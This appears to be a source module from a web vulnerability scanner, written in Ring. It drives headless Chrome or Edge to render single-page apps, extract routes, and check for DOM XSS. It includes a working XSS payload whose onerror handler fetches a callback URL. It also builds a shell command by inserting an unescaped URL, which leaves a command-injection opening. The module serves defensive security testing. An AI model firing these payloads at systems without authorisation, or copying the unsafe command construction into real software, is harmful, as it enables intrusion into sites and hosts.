/*
* Module: core/m5_browser.ring
* Description: [M5] HeadlessBrowserOracle - Optional headless Chromium/Edge
*              runner for SPA DOM rendering and deterministic DOM XSS callback
*              proof (with pluggable mock runner for headless CI tests).
*              No func main() allowed in core library modules.
*/

load "stdlibcore.ring"
load "ringregex.ring"

class HeadlessBrowserOracle {

    cBrowserBin  = ""
    oMockRunner  = NULL

    func init() {
        cBrowserBin = detectBrowserBinary()
        oMockRunner = NULL
    }

    func setMockRunner(oMock) {
        oMockRunner = oMock
    }

    func isAvailable() {
        return (oMockRunner != NULL) or (len(cBrowserBin) > 0)
    }

    func detectBrowserBinary() {
        if iswindows() {
            aWinPaths = [
                "C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
                "C:\Program Files\Microsoft\Edge\Application\msedge.exe",
                "C:\Program Files\Google\Chrome\Application\chrome.exe",
                "C:\Program Files (x86)\Google\Chrome\Application\chrome.exe"
            ]
            for cP in aWinPaths {
                if fexists(cP) { return cP }
            }
        else
            aUnixBins = ["google-chrome", "chromium", "chromium-browser", "microsoft-edge"]
            for cB in aUnixBins {
                if fexists("/usr/bin/" + cB) { return "/usr/bin/" + cB }
            }
        }
        return ""
    }

    /*
    * Function: renderDOM
    * Description: Renders a URL using headless Chrome/Edge (--dump-dom) or mock runner.
    * Outputs: [:ok, :dom, :error]
    */
    func renderDOM(cUrl) {
        if oMockRunner != NULL {
            return oMockRunner.renderDOM(cUrl)
        }
        if len(cBrowserBin) = 0 {
            return [:ok = false, :dom = "", :error = "NO_HEADLESS_BROWSER_INSTALLED"]
        }
        if iswindows() {
            try { system('if not exist "data" mkdir "data" >nul 2>nul') catch }
            cTmpOut = "data\tmp_aegis_dom_" + floor(clock()) + ".html"
            cCmd = '"' + cBrowserBin + '" --headless=new --disable-gpu --no-sandbox --virtual-time-budget=4000 --dump-dom "' + cUrl + '" > "' + cTmpOut + '" 2>nul'
        else
            try { system('mkdir -p "data" >/dev/null 2>&1') catch }
            cTmpOut = "data/tmp_aegis_dom_" + floor(clock()) + ".html"
            cCmd = '"' + cBrowserBin + '" --headless=new --disable-gpu --no-sandbox --virtual-time-budget=4000 --dump-dom "' + cUrl + '" > "' + cTmpOut + '" 2>/dev/null'
        }
        try {
            system(cCmd)
            if fexists(cTmpOut) {
                cDom = read(cTmpOut)
                remove(cTmpOut)
                return [:ok = true, :dom = cDom, :error = ""]
            }
        catch
        }
        return [:ok = false, :dom = "", :error = "BROWSER_EXEC_FAILED"]
    }

    /*
    * Function: extractSpaRoutes
    * Description: Extracts SPA <a href> and /api/ * routes from rendered DOM.
    */
    func extractSpaRoutes(cDom) {
        aRoutes = []
        if not isstring(cDom) or len(cDom) = 0 { return aRoutes }
        oHref = new RegEx('href=["\x27](\/[a-zA-Z0-9_\-\/\.\?\=&]*)["\x27]', 0)
        aAll  = oHref.findAll(cDom)
        for aM in aAll {
            if islist(aM) and len(aM) >= 2 and len(aM[2]) > 0 {
                addUniqStr(aRoutes, aM[2])
            }
        }
        return aRoutes
    }

    /*
    * Function: probeDOMXSS
    * Description: Tests a URL with a callback-emitting DOM XSS payload via
    *              headless browser. Returns PROVEN only if callback nonce arrives.
    */
    func probeDOMXSS(cBaseUrl, cPath, cParam, oProber) {
        if not isAvailable() or oProber = NULL { return NULL }
        cNonce   = oProber.nextNonce("DOMXSS")
        cCbUrl   = oProber.cCallbackBase + cNonce
        cPayload = "<img src=x onerror=fetch('" + cCbUrl + "')>"
        cProbe   = cPath + "?" + cParam + "=" + cPayload
        cFullUrl = cBaseUrl + cProbe
        if left(cPath, 1) != "/" { cFullUrl = cBaseUrl + "/" + cProbe }

        oRes = renderDOM(cFullUrl)
        if not oRes[:ok] { return NULL }

        if oProber.hasCallbackNonce(cNonce) or substr("" + oRes[:dom], "CALLBACK_RECEIVED:" + cNonce) > 0 {
            return [
                :status           = "PROVEN",
                :playbook         = "dom_xss",
                :severity         = "HIGH",
                :endpoint         = cPath,
                :param            = cParam,
                :poc              = cProbe,
                :evidence         = f"Headless Browser DOM XSS callback nonce {cNonce} verified",
                :recommended_gate = "DOM_Sink_Sanitization_CSP_Gate",
                :mitre_refs       = ["T1059.007 (JavaScript)", "T1190 (Exploit Public-Facing App)"],
                :shield_status    = "PROVEN_VULNERABLE"
            ]
        }
        return NULL
    }

    private

    func addUniqStr(aList, cVal) {
        for x in aList { if x = cVal { return } }
        aList + cVal
    }
}
